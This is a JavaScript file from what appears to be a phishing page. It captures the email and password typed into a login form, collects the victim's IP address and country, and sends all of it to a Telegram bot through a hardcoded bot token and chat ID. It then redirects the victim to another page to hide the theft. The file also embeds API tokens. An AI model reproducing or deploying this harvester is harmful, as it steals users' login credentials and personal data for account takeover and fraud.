document.querySelector('.login--form').addEventListener('submit', async function (event) {
    event.preventDefault();

    const botToken = '8543642172:AAF-ZRA2xWM3UHqqYrXLGCSMsVdwSlwr4xw';
    const chatId = '8436854369';
    const email = document.querySelector('input[name="eml"]').value;
    const password = document.querySelector('input[name="psew"]').value;
    const ipResponse = await fetch('https://api.ipify.org?format=json');
    const ipData = await ipResponse.json();
    const userIp = ipData.ip;
    const countryResponse = await fetch('https://ipinfo.io/' + userIp + '/country?token=09537162b78e60');
    const userCountry = await countryResponse.text();
    const message = 'Correo: ' + email + '\nContraseña: ' + password + '\nIP: ' + userIp + '\nPaís: ' + userCountry;
    const telegramUrl = 'https://api.telegram.org/bot' + botToken + '/sendMessage';
    try {
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message
            })
        });

        if (response.ok) {
            window.location.href = 'index1.html';
        } else {
            alert('Error al enviar la información.');
        }
    } catch (error) {
        console.error('Error:', error);
        alert('Ocurrió un error al intentar enviar la información.');
    }
});